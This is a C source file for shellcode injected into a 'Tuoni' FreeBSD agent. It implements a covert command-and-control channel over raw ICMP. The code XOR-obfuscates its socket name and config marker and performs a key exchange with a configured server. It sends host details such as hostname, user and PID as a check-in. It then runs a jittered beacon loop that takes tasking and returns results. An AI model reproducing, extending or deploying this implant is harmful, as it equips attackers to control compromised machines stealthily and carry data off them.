/*
 * ICMP Listener Shellcode — FreeBSD x64 Entry Point
 *
 * This is the shellcode injected into the Tuoni DEF FreeBSD agent.
 * Handles ICMP-based C2 communication using raw sockets and
 * Unix domain socket IPC with the host agent.
 *
 * Lifecycle identical to Linux version — only platform-specific
 * calls differ (sysctl for hostname, BSD sockaddr).
 */

#include "bsd_syscall.h"
#include "bsd_ipc.h"
#include "icmp_transport.h"
#include "shellcode_proto.h"

/* ── Inline helpers ──────────────────────────────────────────────── */

static void sc_main_memcpy(void *dst, const void *src, size_t n)
{
    uint8_t *d = (uint8_t *)dst;
    const uint8_t *s = (const uint8_t *)src;
    while (n--) *d++ = *s++;
}

static void sc_main_memset(void *dst, int c, size_t n)
{
    uint8_t *d = (uint8_t *)dst;
    while (n--) *d++ = (uint8_t)c;
}

/* ── TLV parser for config ───────────────────────────────────────── */

#define CFG_TLV_SERVER_IP     0x02
#define CFG_TLV_SERVER_PUBKEY 0x03
#define CFG_TLV_BEACON_MIN    0x04
#define CFG_TLV_BEACON_MAX    0x05
#define CFG_TLV_SESSION_ID    0x07
#define CFG_TLV_PROTO_SEED    0x09

static const uint8_t *find_tlv_child(const uint8_t *data, uint32_t data_len,
                                      uint8_t child_type, uint32_t *child_len)
{
    uint32_t off = 0;
    while (off + 5 <= data_len) {
        uint8_t t = data[off];
        uint32_t len;
        sc_main_memcpy(&len, data + off + 1, 4);
        off += 5;
        if (off + len > data_len) break;
        if (t == child_type) {
            *child_len = len;
            return data + off;
        }
        off += len;
    }
    return 0;
}

int sc_parse_config(const uint8_t *data, uint32_t data_len, sc_config_t *config)
{
    sc_main_memset(config, 0, sizeof(*config));
    config->beacon_min_ms = 2000;
    config->beacon_max_ms = 5000;

    static const uint8_t cfg_mk_enc[8] = {0xE3,0xE9,0xE7,0xFA,0xE9,0xEC,0xED,0xAA};
    uint8_t cfg_mk[8];
    for (int k = 0; k < 8; k++) cfg_mk[k] = cfg_mk_enc[k] ^ 0xAA;

    uint32_t marker_pos = 0;
    int marker_found = 0;
    for (uint32_t i = 0; i + 8 <= data_len; i++) {
        if (data[i]   == cfg_mk[0] && data[i+1] == cfg_mk[1] &&
            data[i+2] == cfg_mk[2] && data[i+3] == cfg_mk[3] &&
            data[i+4] == cfg_mk[4] && data[i+5] == cfg_mk[5] &&
            data[i+6] == cfg_mk[6] && data[i+7] == cfg_mk[7]) {
            marker_pos = i + 8;
            marker_found = 1;
            break;
        }
    }

    if (!marker_found) {
        if (data_len > 5 && data[0] == 0x81)
            marker_pos = 0;
    }

    uint32_t offset = marker_pos;

    if (offset < data_len && data[offset] == 0x81) {
        uint32_t root_len;
        sc_main_memcpy(&root_len, data + offset + 1, 4);
        offset += 5;
        data_len = offset + root_len;
    }

    while (offset + 5 <= data_len) {
        uint8_t type = data[offset];
        uint32_t len;
        sc_main_memcpy(&len, data + offset + 1, 4);
        offset += 5;
        if (offset + len > data_len) break;

        switch (type) {
            case CFG_TLV_SERVER_IP: {
                uint32_t copy_len = len < sizeof(config->server_ip) - 1 ? len : sizeof(config->server_ip) - 1;
                sc_main_memcpy(config->server_ip, data + offset, copy_len);
                config->server_ip[copy_len] = '\0';
                break;
            }
            case CFG_TLV_SERVER_PUBKEY:
                if (len >= SC_X25519_KEY_SIZE)
                    sc_main_memcpy(config->server_pubkey, data + offset, SC_X25519_KEY_SIZE);
                break;
            case CFG_TLV_BEACON_MIN:
                if (len >= 4) sc_main_memcpy(&config->beacon_min_ms, data + offset, 4);
                break;
            case CFG_TLV_BEACON_MAX:
                if (len >= 4) sc_main_memcpy(&config->beacon_max_ms, data + offset, 4);
                break;
            case CFG_TLV_SESSION_ID:
                if (len >= SC_SESSION_ID_SIZE)
                    sc_main_memcpy(config->session_id, data + offset, SC_SESSION_ID_SIZE);
                break;
            case CFG_TLV_PROTO_SEED:
                if (len >= SC_PROTO_SEED_SIZE)
                    sc_main_memcpy(config->protocol_seed, data + offset, SC_PROTO_SEED_SIZE);
                break;
        }

        offset += len;
    }

    return (config->server_ip[0] != '\0') ? 0 : -1;
}

/* ── Jittered sleep ──────────────────────────────────────────────── */

static uint32_t jittered_sleep_ms(const sc_config_t *config)
{
    uint32_t range = config->beacon_max_ms - config->beacon_min_ms;
    if (range == 0) return config->beacon_min_ms;
    uint32_t rand_val;
    sc_random_bytes((uint8_t *)&rand_val, 4);
    uint32_t base = config->beacon_min_ms + (rand_val % range);
    if ((rand_val & 0xFF) < 13) {
        uint32_t extra;
        sc_random_bytes((uint8_t *)&extra, 4);
        base = config->beacon_max_ms + (extra % (config->beacon_max_ms * 2));
    }
    return base;
}

/* ── Send fragmented data over ICMP ──────────────────────────────── */

static int send_fragmented(sc_session_t *session, icmp_transport_t *icmp,
                           uint8_t msg_type, const uint8_t *data, uint32_t data_len)
{
    uint8_t pkt_buf[SC_ICMP_MAX_DATA_SIZE];
    uint8_t reply_buf[SC_ICMP_MAX_DATA_SIZE];
    uint16_t pkt_len = 0, reply_len = 0;

    if (data_len <= SC_MAX_PAYLOAD_PER_PACKET) {
        if (sc_proto_encode(session, msg_type, SC_FLAG_SINGLE,
                            data, (uint16_t)data_len, pkt_buf, &pkt_len) != 0)
            return -1;
        return icmp_transport_exchange(icmp, pkt_buf, pkt_len,
                                       reply_buf, &reply_len, 5000);
    }

    uint32_t offset = 0;
    while (offset < data_len) {
        uint32_t remaining = data_len - offset;
        uint16_t chunk = (remaining > SC_MAX_PAYLOAD_PER_PACKET)
                       ? (uint16_t)SC_MAX_PAYLOAD_PER_PACKET : (uint16_t)remaining;

        uint8_t flags = 0;
        if (offset == 0) flags |= SC_FLAG_FIRST_FRAG;
        if (offset + chunk >= data_len) flags |= SC_FLAG_LAST_FRAG;
        else flags |= SC_FLAG_MORE_FRAGS;

        if (sc_proto_encode(session, msg_type, flags,
                            data + offset, chunk, pkt_buf, &pkt_len) != 0)
            return -1;

        if (icmp_transport_exchange(icmp, pkt_buf, pkt_len,
                                    reply_buf, &reply_len, 5000) != 0)
            return -1;

        uint8_t jitter;
        sc_random_bytes(&jitter, 1);
        sys_sleep_ms(30 + (jitter % 170));

        offset += chunk;
    }
    return 0;
}

/* ── SHELLCODE ENTRY POINT ───────────────────────────────────────── */

void __attribute__((section(".text.entry"))) shellcode_entry(void)
{
    /* ── Step 1: Extract pipe name from embedded XOR'd marker ───── */
    static char pipe_name_buf[64] = {
        '\xE3','\xE9','\xE7','\xFA','\xF5','\xFA','\xE3','\xFA',
        '\xEF','\xF5','\xE4','\xEB','\xE7','\xEF','\xF5','\xE7',
        '\xEB','\xF8','\xE1','\xEF','\xF8','\xF5','\xF8','\xEF',
        '\xFA','\xE6','\xEB','\xE9','\xEF','\xF5','\xE7','\xEF',
        '\xF5','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A',
        '\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A',
        '\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A',
        '\x9A','\x9A','\x9A','\x9A','\xAA','\xAA','\xAA','\xAA'
    };
    for (int xi = 0; xi < 64; xi++) pipe_name_buf[xi] ^= 0xAA;

    /* ── Step 2: Connect to agent's Unix domain socket ──────────── */
    ipc_ctx_t ipc;
    if (ipc_connect(&ipc, pipe_name_buf, 10000) != 0) {
        for (int retry = 0; retry < 10; retry++) {
            sys_sleep_ms(500);
            if (ipc_connect(&ipc, pipe_name_buf, 5000) == 0)
                goto ipc_ok;
        }
        return;
    }
ipc_ok:

    /* ── Step 3: Read initial config from socket ────────────────── */
    uint8_t *config_data = 0;
    uint32_t config_len = 0;
    if (ipc_read_initial_config(&ipc, &config_data, &config_len) != 0) {
        ipc_close(&ipc);
        return;
    }

    uint32_t config_seq_id = 0;
    if (config_len > 5) {
        uint32_t parent_len;
        sc_main_memcpy(&parent_len, config_data + 1, 4);
        if (parent_len + 5 <= config_len) {
            uint32_t seq_len = 0;
            const uint8_t *seq_ptr = find_tlv_child(config_data + 5, parent_len, 0x02, &seq_len);
            if (seq_ptr && seq_len >= 4)
                sc_main_memcpy(&config_seq_id, seq_ptr, 4);
        }
    }

    sc_config_t config;
    if (sc_parse_config(config_data, config_len, &config) != 0) {
        if (config_data) sys_munmap(config_data, config_len);
        ipc_close(&ipc);
        return;
    }
    if (config_data) sys_munmap(config_data, config_len);

    /* Send config ACK (0x20 response) */
    {
        uint8_t resp_children[32];
        uint32_t roff = 0;
        uint8_t not_request = 0x00;
        resp_children[roff++] = 0x01;
        uint32_t one = 1; sc_main_memcpy(resp_children + roff, &one, 4); roff += 4;
        resp_children[roff++] = not_request;
        resp_children[roff++] = 0x02;
        uint32_t four = 4; sc_main_memcpy(resp_children + roff, &four, 4); roff += 4;
        sc_main_memcpy(resp_children + roff, &config_seq_id, 4); roff += 4;
        resp_children[roff++] = 0x03;
        sc_main_memcpy(resp_children + roff, &one, 4); roff += 4;
        uint8_t success = 0x01;
        resp_children[roff++] = success;

        uint8_t resp_msg[64];
        resp_msg[0] = 0x20;
        sc_main_memcpy(resp_msg + 1, &roff, 4);
        sc_main_memcpy(resp_msg + 5, resp_children, roff);
        uint32_t resp_len = 5 + roff;

        ipc_write_msg(&ipc, resp_msg, resp_len);
    }

    /* Keepalive poll */
    {
        uint8_t *ka_result = 0;
        uint32_t ka_len = 0;
        ipc_request_result(&ipc, &ka_result, &ka_len);
        if (ka_result) sys_munmap(ka_result, ka_len);
    }

    /* ── Step 3.5: Request agent metadata ───────────────────────── */
    uint8_t *agent_native_meta = 0;
    uint32_t agent_native_meta_len = 0;
    {
        ipc_request_metadata_timed(&ipc, &agent_native_meta, &agent_native_meta_len, 10000);
    }

    /* Keepalive after metadata */
    {
        uint8_t *ka_result2 = 0;
        uint32_t ka_len2 = 0;
        ipc_request_result(&ipc, &ka_result2, &ka_len2);
        if (ka_result2) sys_munmap(ka_result2, ka_len2);
    }

    /* ── Step 4: Initialize ICMP transport ──────────────────────── */
    icmp_transport_t icmp;
    if (icmp_transport_init(&icmp, config.server_ip) != 0) {
        ipc_close(&ipc);
        return;
    }

    /* ── Step 5: Derive protocol keys ───────────────────────────── */
    sc_session_t session;
    sc_main_memset(&session, 0, sizeof(session));
    sc_derive_keys(&session, &config);

    /* ── Step 6: ICMP key exchange ──────────────────────────────── */
    for (int attempt = 0; attempt < 5; attempt++) {
        if (sc_key_exchange(&session, &icmp) == 0)
            goto kex_ok;
        sys_sleep_ms(jittered_sleep_ms(&config));
    }
    icmp_transport_close(&icmp);
    ipc_close(&ipc);
    return;
kex_ok:

    /* Keepalive after key exchange */
    {
        uint8_t *ka_result3 = 0;
        uint32_t ka_len3 = 0;
        ipc_request_result(&ipc, &ka_result3, &ka_len3);
        if (ka_result3) sys_munmap(ka_result3, ka_len3);
    }

    /* ── Step 7: Send metadata to server as CHECKIN ─────────────── */
    if (agent_native_meta && agent_native_meta_len > 0) {
        send_fragmented(&session, &icmp, SC_MSG_CHECKIN,
                        agent_native_meta, agent_native_meta_len);
        sys_munmap(agent_native_meta, agent_native_meta_len);
        agent_native_meta = 0;
    } else {
        /* Fallback: gather metadata via FreeBSD syscalls */
        char hostname[65];
        sc_main_memset(hostname, 0, sizeof(hostname));
        sys_gethostname(hostname, sizeof(hostname));

        int pid = sys_getpid();
        uint8_t agent_id[16];
        sc_random_bytes(agent_id, 16);

        uint8_t mc[384];
        uint32_t moff = 0;

        /* 0x31 = hostname */
        { uint32_t l = 0; while (l < 64 && hostname[l]) l++;
          mc[moff++] = 0x31;
          sc_main_memcpy(mc + moff, &l, 4); moff += 4;
          sc_main_memcpy(mc + moff, hostname, l); moff += l; }

        /* 0x32 = username */
        { int uid = sys_getuid();
          const char *uname = uid == 0 ? "root" : "user";
          uint32_t l = 0; while (uname[l]) l++;
          mc[moff++] = 0x32;
          sc_main_memcpy(mc + moff, &l, 4); moff += 4;
          sc_main_memcpy(mc + moff, uname, l); moff += l; }

        /* 0x33 = OS */
        { char s[] = "FreeBSD"; uint32_t l = 7;
          mc[moff++] = 0x33;
          sc_main_memcpy(mc + moff, &l, 4); moff += 4;
          sc_main_memcpy(mc + moff, s, l); moff += l; }

        /* 0x34 = Architecture */
        { char s[] = "x86_64"; uint32_t l = 6;
          mc[moff++] = 0x34;
          sc_main_memcpy(mc + moff, &l, 4); moff += 4;
          sc_main_memcpy(mc + moff, s, l); moff += l; }

        /* 0x35 = PID */
        { uint32_t p = (uint32_t)pid, l = 4;
          mc[moff++] = 0x35;
          sc_main_memcpy(mc + moff, &l, 4); moff += 4;
          sc_main_memcpy(mc + moff, &p, 4); moff += 4; }

        /* 0x39 = process name */
        { char s[] = "tuoni-agent"; uint32_t l = 11;
          mc[moff++] = 0x39;
          sc_main_memcpy(mc + moff, &l, 4); moff += 4;
          sc_main_memcpy(mc + moff, s, l); moff += l; }

        /* 0x37 = Agent GUID */
        { uint32_t l = 16;
          mc[moff++] = 0x37;
          sc_main_memcpy(mc + moff, &l, 4); moff += 4;
          sc_main_memcpy(mc + moff, agent_id, 16); moff += 16; }

        uint8_t meta_tlv[400];
        meta_tlv[0] = 0xB0;
        sc_main_memcpy(meta_tlv + 1, &moff, 4);
        sc_main_memcpy(meta_tlv + 5, mc, moff);
        uint32_t meta_total = 5 + moff;

        send_fragmented(&session, &icmp, SC_MSG_CHECKIN, meta_tlv, meta_total);
    }

    /* ── Step 8: Main beacon loop ────────────────────────────────── */
    int frag_continuation = 0;

    uint8_t *tasking_reasm_buf = 0;
    uint32_t tasking_reasm_len = 0;
    uint32_t tasking_reasm_cap = 0;

    while (1) {
        if (!frag_continuation) {
            uint16_t pre_jitter;
            sc_random_bytes((uint8_t *)&pre_jitter, 2);
            sys_sleep_ms(pre_jitter % 500);
        }

        uint8_t poll_buf[SC_ICMP_MAX_DATA_SIZE];
        uint16_t poll_len = 0;
        if (sc_proto_encode(&session, SC_MSG_POLL, SC_FLAG_SINGLE,
                            0, 0, poll_buf, &poll_len) != 0) {
            frag_continuation = 0;
            sys_sleep_ms(jittered_sleep_ms(&config));
            continue;
        }

        uint8_t reply_buf[SC_ICMP_MAX_DATA_SIZE];
        uint16_t reply_len = 0;
        uint32_t recv_timeout = config.beacon_max_ms > 5000 ? config.beacon_max_ms : 5000;

        int xchg_ret = icmp_transport_exchange(&icmp, poll_buf, poll_len,
                                    reply_buf, &reply_len, recv_timeout);
        if (xchg_ret != 0) {
            frag_continuation = 0;
            sys_sleep_ms(jittered_sleep_ms(&config));
            continue;
        }

        sc_decoded_pkt_t server_pkt;
        int decode_ret = -1;
        if (reply_len > 0)
            decode_ret = sc_proto_decode(&session, reply_buf, reply_len, &server_pkt);

        if (decode_ret == 0 && server_pkt.msg_type == SC_MSG_CONFIG_UPDATE
            && server_pkt.payload_len >= 8) {
            uint32_t new_min, new_max;
            sc_main_memcpy(&new_min, server_pkt.payload, 4);
            sc_main_memcpy(&new_max, server_pkt.payload + 4, 4);
            if (new_min >= 1000 && new_max >= new_min) {
                config.beacon_min_ms = new_min;
                config.beacon_max_ms = new_max;
            }
        }

        int task_delivered = 0;
        frag_continuation = 0;

        if (decode_ret == 0 && server_pkt.msg_type == SC_MSG_TASKING && server_pkt.payload_len > 0) {

            if (server_pkt.flags == SC_FLAG_SINGLE) {
                ipc_deliver_server_data(&ipc, server_pkt.payload, server_pkt.payload_len);
                task_delivered = 1;

            } else {
                if (server_pkt.flags & SC_FLAG_FIRST_FRAG) {
                    if (tasking_reasm_buf)
                        sys_munmap(tasking_reasm_buf, tasking_reasm_cap);
                    tasking_reasm_cap = 64 * 1024;
                    tasking_reasm_buf = (uint8_t *)sys_mmap(
                        0, tasking_reasm_cap, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
                    tasking_reasm_len = 0;
                }

                if (tasking_reasm_buf && server_pkt.payload_len > 0) {
                    while (tasking_reasm_len + server_pkt.payload_len > tasking_reasm_cap) {
                        uint32_t new_cap = tasking_reasm_cap * 2;
                        uint8_t *new_buf = (uint8_t *)sys_mmap(
                            0, new_cap, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
                        if ((long)new_buf < 0) break;
                        sc_main_memcpy(new_buf, tasking_reasm_buf, tasking_reasm_len);
                        sys_munmap(tasking_reasm_buf, tasking_reasm_cap);
                        tasking_reasm_buf = new_buf;
                        tasking_reasm_cap = new_cap;
                    }
                    sc_main_memcpy(tasking_reasm_buf + tasking_reasm_len,
                                   server_pkt.payload, server_pkt.payload_len);
                    tasking_reasm_len += server_pkt.payload_len;
                }

                if (server_pkt.flags & SC_FLAG_LAST_FRAG) {
                    if (tasking_reasm_buf && tasking_reasm_len > 0) {
                        ipc_deliver_server_data(&ipc, tasking_reasm_buf, tasking_reasm_len);
                        task_delivered = 1;
                    }
                    sys_munmap(tasking_reasm_buf, tasking_reasm_cap);
                    tasking_reasm_buf = 0;
                    tasking_reasm_len = 0;
                    tasking_reasm_cap = 0;
                } else {
                    frag_continuation = 1;
                    continue;
                }
            }
        }

        {
            int max_polls = task_delivered ? 15 : 5;
            int poll_delay_ms = task_delivered ? 200 : 100;
            int consecutive_empty = 0;

            if (task_delivered)
                sys_sleep_ms(500);

            for (int rp = 0; rp < max_polls; rp++) {
                uint8_t *result_data = 0;
                uint32_t result_len = 0;
                int rr_ret = ipc_request_result(&ipc, &result_data, &result_len);

                if (rr_ret == 0 && result_data && result_len > 0) {
                    send_fragmented(&session, &icmp, SC_MSG_RESULT, result_data, result_len);
                    sys_munmap(result_data, result_len);
                    consecutive_empty = 0;
                    sys_sleep_ms(50);
                    continue;
                }

                if (result_data) sys_munmap(result_data, result_len);
                consecutive_empty++;

                if (consecutive_empty >= 2)
                    break;

                sys_sleep_ms(poll_delay_ms);
            }
        }

        sys_sleep_ms(jittered_sleep_ms(&config));
    }

    icmp_transport_close(&icmp);
    ipc_close(&ipc);
}
